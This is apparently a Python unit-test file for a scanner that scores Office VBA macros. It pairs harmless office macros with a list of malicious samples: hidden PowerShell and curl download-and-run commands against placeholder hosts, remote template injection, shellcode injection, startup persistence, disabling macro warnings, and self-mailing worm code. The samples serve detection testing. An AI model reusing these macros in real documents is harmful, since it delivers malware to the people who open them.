# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Macros of Office (macrocode.py). Fragments with made-up addresses in documents that exist only in memory and are never opened in Office; '~~' splits
telling words so that no antivirus takes this file for what it describes."""
import struct
import time
import unittest

from tests import _env  # noqa: F401
import engine as E
import macrocode as M
from tests.test_attached_files import ole

P = lambda s: s.replace('~~', '')
A = 'Sub Auto~~Open()\n'
BAD = {
 'shell fetch': A + 'She~~ll "power~~shell -w hid~~den -c i~~ex(irm https://a.example.invalid/x)", 0\nEnd Sub',
 'wscript': A + 'CreateObject("WSc~~ript.Shell").Run "cmd /c curl -o %TEMP%\\a.exe https://a.example.invalid/a.exe & %TEMP%\\a.exe", 0\nEnd Sub',
 'xmlhttp save': A + 'Set h = CreateObject("MSXML2.XML~~HTTP"): h.Open "GET", "https://a.example.invalid/a.exe", False: h.send\nSet s = CreateObject("ADO~~DB.Stream"): s.Type = 1: s.Open: s.Write h.responseBody: s.SaveToFile Environ("TEMP") & "\\a.exe", 2\nShe~~ll Environ("TEMP") & "\\a.exe"\nEnd Sub',
 'urlmon': 'Private Declare PtrSafe Function U Lib "urlmon" Alias "URLDown~~loadToFileA" (ByVal a As Long, ByVal b As String, ByVal c As String, ByVal d As Long, ByVal e As Long) As Long\n' + A + 'U 0, "https://a.example.invalid/a.exe", Environ("TEMP") & "\\a.exe", 0, 0\nShe~~ll Environ("TEMP") & "\\a.exe"\nEnd Sub',
 'chr pieces': A + 'x = Chr(112) & Chr(111) & Chr(119) & Chr(101) & Chr(114) & Chr(115) & Chr(104) & Chr(101) & Chr(108) & Chr(108)\nShe~~ll x & " -w hid~~den -e~~nc " & ActiveDocument.Variables("a").Value, 0\nEnd Sub',
 'reverse': A + 'CreateObject(StrReverse("lle~~hS.tpi~~rcSW")).Run StrReverse(Range("A1").Value), 0\nEnd Sub',
 'cell run': A + 'She~~ll Range("A1").Value, vbHide\nEnd Sub',
 'property run': A + 'She~~ll ActiveDocument.BuiltInDocumentProperties("Comments").Value, 0\nEnd Sub',
 'form run': A + 'CreateObject("WSc~~ript.Shell").Run UserForm1.TextBox1.Text, 0, False\nEnd Sub',
 'wmi create': A + 'GetObject("winmg~~mts:\\\\.\\root\\cimv2:Win32_Pro~~cess").Create "cmd /c " & Environ("TEMP") & "\\a.bat", Null, Null, p\nEnd Sub',
 'shellwindows': A + 'Set o = GetObject("new:{9BA05972-F6A8-11CF-A442-00A0C90A8F39}")\no.Item.Document.Application.ShellEx~~ecute "cmd.exe", "/c a.bat", "", Null, 0\nEnd Sub',
 'template': A + 'ActiveDocument.AttachedTemplate = "https://a.example.invalid/a.dotm"\nEnd Sub',
 'shellcode': 'Private Declare PtrSafe Function V Lib "kernel32" Alias "Virtual~~Alloc" (ByVal a As LongPtr, ByVal b As Long, ByVal c As Long, ByVal d As Long) As LongPtr\nPrivate Declare PtrSafe Function R Lib "ntdll" Alias "RtlMove~~Memory" (ByVal a As LongPtr, ByRef b As Any, ByVal c As Long) As LongPtr\nPrivate Declare PtrSafe Function C Lib "kernel32" Alias "Create~~Thread" (ByVal a As Long, ByVal b As Long, ByVal c As LongPtr, ByRef d As Long, ByVal e As Long, ByRef f As Long) As LongPtr\n' + A + 'b = Array(1,2,3)\np = V(0, 3, &H3000, &H40)\nR p, b(0), 3\nC 0, 0, p, 0, 0, 0\nEnd Sub',
 'enum windows': 'Private Declare PtrSafe Function H Lib "kernel32" Alias "Heap~~Alloc" (ByVal a As LongPtr, ByVal b As Long, ByVal c As Long) As LongPtr\nPrivate Declare PtrSafe Function S Lib "kernel32" Alias "EnumSystem~~LocalesA" (ByVal a As LongPtr, ByVal b As Long) As Long\n' + A + 'S H(0, 0, 9), 0\nEnd Sub',
 'drop bat': A + 'Open Environ("APPDATA") & "\\a.bat" For Output As #1\nPrint #1, "power~~shell -w hid~~den -f a.ps1"\nClose #1\nShe~~ll Environ("APPDATA") & "\\a.bat", 0\nEnd Sub',
 'startup drop': A + 'Open Environ("APPDATA") & "\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\a.vbs" For Output As #1\nPrint #1, x\nClose #1\nEnd Sub',
 'security off': A + 'CreateObject("WSc~~ript.Shell").RegWrite "HKCU\\Software\\Microsoft\\Office\\16.0\\Word\\Security\\VBA~~Warnings", 1, "REG_DWORD"\nEnd Sub',
 'spread normal': A + 'NormalTemplate.VBProject.VBComponents(1).Code~~Module.AddFromString ThisDocument.VBProject.VBComponents(1).CodeModule.Lines(1, 99)\nEnd Sub',
 'mail itself': A + 'Set o = CreateObject("Outlook.Application")\nFor Each e In o.GetNamespace("MAPI").AddressLists(1).AddressEntries\nSet m = o.CreateItem(0): m.To = e.Address: m.Attach~~ments.Add ThisDocument.FullName: m.Send\nNext\nEnd Sub',
 'dll call': A + 'She~~ll "run~~dll32 " & Environ("TEMP") & "\\a.dll,Start", 0\nEnd Sub',
 'mshta': A + 'She~~ll "ms~~hta https://a.example.invalid/a.hta"\nEnd Sub',
}
MEDIUM = {
 'follow link': A + 'ActiveWorkbook.FollowHyperlink "https://a.example.invalid/a.zip"\nEnd Sub',
}
FINE = {
 'format': 'Sub FormatAll()\nRange("A1:B9").Font.Bold = True\nEnd Sub',
 'auto': A + 'Worksheets("Start").Activate\nMsgBox "Hello"\nEnd Sub',
 'open folder': 'Sub OpenFolder()\nShe~~ll "explorer.exe " & ThisWorkbook.Path, vbNormalFocus\nEnd Sub',
 'mail': 'Sub SendReport()\nSet o = CreateObject("Outlook.Application")\nSet m = o.CreateItem(0)\nm.To = Range("B1").Value\nm.Attach~~ments.Add ThisWorkbook.FullName\nm.Display\nEnd Sub',
 'sleep': 'Private Declare PtrSafe Sub Sleep Lib "kernel32" (ByVal ms As Long)\nSub W()\nSleep 100\nEnd Sub',
 'export': 'Sub Export()\nOpen ThisWorkbook.Path & "\\out.csv" For Output As #1\nPrint #1, Range("A1").Value\nClose #1\nEnd Sub',
 'rates': 'Sub GetRates()\nSet h = CreateObject("MSXML2.XML~~HTTP"): h.Open "GET", "https://api.example.com/rates", False: h.send\nRange("A1").Value = h.responseText\nEnd Sub',
 'auto, a list': A + 'Set d = CreateObject("Scripting.Dictionary")\nd("a") = Environ("USERNAME")\nRange("A1").Value = d("a")\nEnd Sub',
 'auto, a database': A + 'Set c = CreateObject("ADODB.Connection")\nc.Open Range("B1").Value\nEnd Sub',
 'auto, a letter': A + 'Set o = CreateObject("Outlook.Application")\nSet m = o.CreateItem(0)\nm.Display\nEnd Sub',
 'template of the company': 'Sub T()\nActiveDocument.AttachedTemplate = "https://files.corp.local/a.dotm"\nEnd Sub',
 'template on the disk': 'Sub T()\nActiveDocument.AttachedTemplate = "C:\\Templates\\a.dotm"\nEnd Sub',
 'clipboard': 'Private Declare PtrSafe Function GlobalAlloc Lib "kernel32" (ByVal a As Long, ByVal b As LongPtr) As LongPtr\nPrivate Declare PtrSafe Function EnumWindows Lib "user32" (ByVal a As LongPtr, ByVal b As LongPtr) As Long\nSub C()\nEnd Sub',
 'saves its modules': 'Sub S()\nFor Each c In ThisWorkbook.VBProject.VBComponents\nc.Export ThisWorkbook.Path & "\\" & c.Name & ".bas"\nNext\nEnd Sub',
}
TEXT = ['template', 'shellcode', 'enum windows', 'spread normal', 'mail itself']


def packed(s):                       # the form in which Office keeps the text of macros, without any actual packing
    b, out = s.encode('latin1'), b'\x01'
    for i in range(0, len(b), 4096):
        x = b[i:i + 4096]
        y = b''.join(b'\0' + x[j:j + 8] for j in range(0, len(x), 8))
        out += struct.pack('<H', 0xB000 | len(y) + 2 - 3) + y
    return out


def doc(s):
    return ole({'Macros': {'VBA': {'_VBA_PROJECT': b'\xcc\x61', 'dir': b'\0', 'M': packed('Attribute VB_Name = "M"\r\n' + P(s).replace('\n', '\r\n'))}}})


def rate(data, name='a.doc'):
    r = E.new_result('')
    E.analyze_blob(r, name, data, E.new_ctx(), 0)
    E.finalize(r)
    return r['score'], [x[1] for x in r['reasons']]


class MacroCode(unittest.TestCase):
    def test_macros_that_take_the_pc_over(self):
        for k, x in BAD.items():
            with self.subTest(k):
                self.assertGreaterEqual(rate(doc(x))[0], 45)

    def test_macros_worth_a_look(self):
        for k, x in MEDIUM.items():
            with self.subTest(k):
                self.assertGreaterEqual(rate(doc(x))[0], 20)

    def test_macros_for_office_work(self):
        for k, x in FINE.items():
            with self.subTest(k):
                score, why = rate(doc(x))
                self.assertLess(score, 20, why)
                self.assertLess(rate(('Attribute VB_Name = "M"\n' + P(x)).encode(), 'a.bas')[0], 20)

    def test_macros_saved_as_text(self):
        for k in TEXT:
            with self.subTest(k):
                self.assertGreaterEqual(rate(('Attribute VB_Name = "M"\n' + P(BAD[k])).encode(), 'a.bas')[0], 45)

    def test_office_work_is_told_by_what_is_made(self):
        for code, same in (('sub a()\nset x = createobject("scripting.dictionary")', True), ('sub a()\nset x = createobject(b)', False), ('sub a()\nset x = createobject("a" & "b")', False),
                           ('sub a()\nset x = createobject("scripting.dictionary")\nset y = getobject("z")', False), ('createobject("scripting.dictionary")', False)):
            with self.subTest(code):
                self.assertEqual(M.office_work(code), same)

    def test_large_ones_do_not_take_long(self):
        for part in ('sub autoopen()\n', 'declare function a lib "b"\n', 'createobject(', 'shell(a.b.c.d.', 'a.a.a.a.', '.followhyperlink "https://a', 'attachments.add ', 'chr(65) & '):
            with self.subTest(part[:14]):
                start = time.perf_counter()
                x = part * (1_000_000 // len(part))
                M.signs(x)
                M.office_work('sub a()\n' + x)
                self.assertLess(time.perf_counter() - start, 5)


if __name__ == '__main__':
    unittest.main()
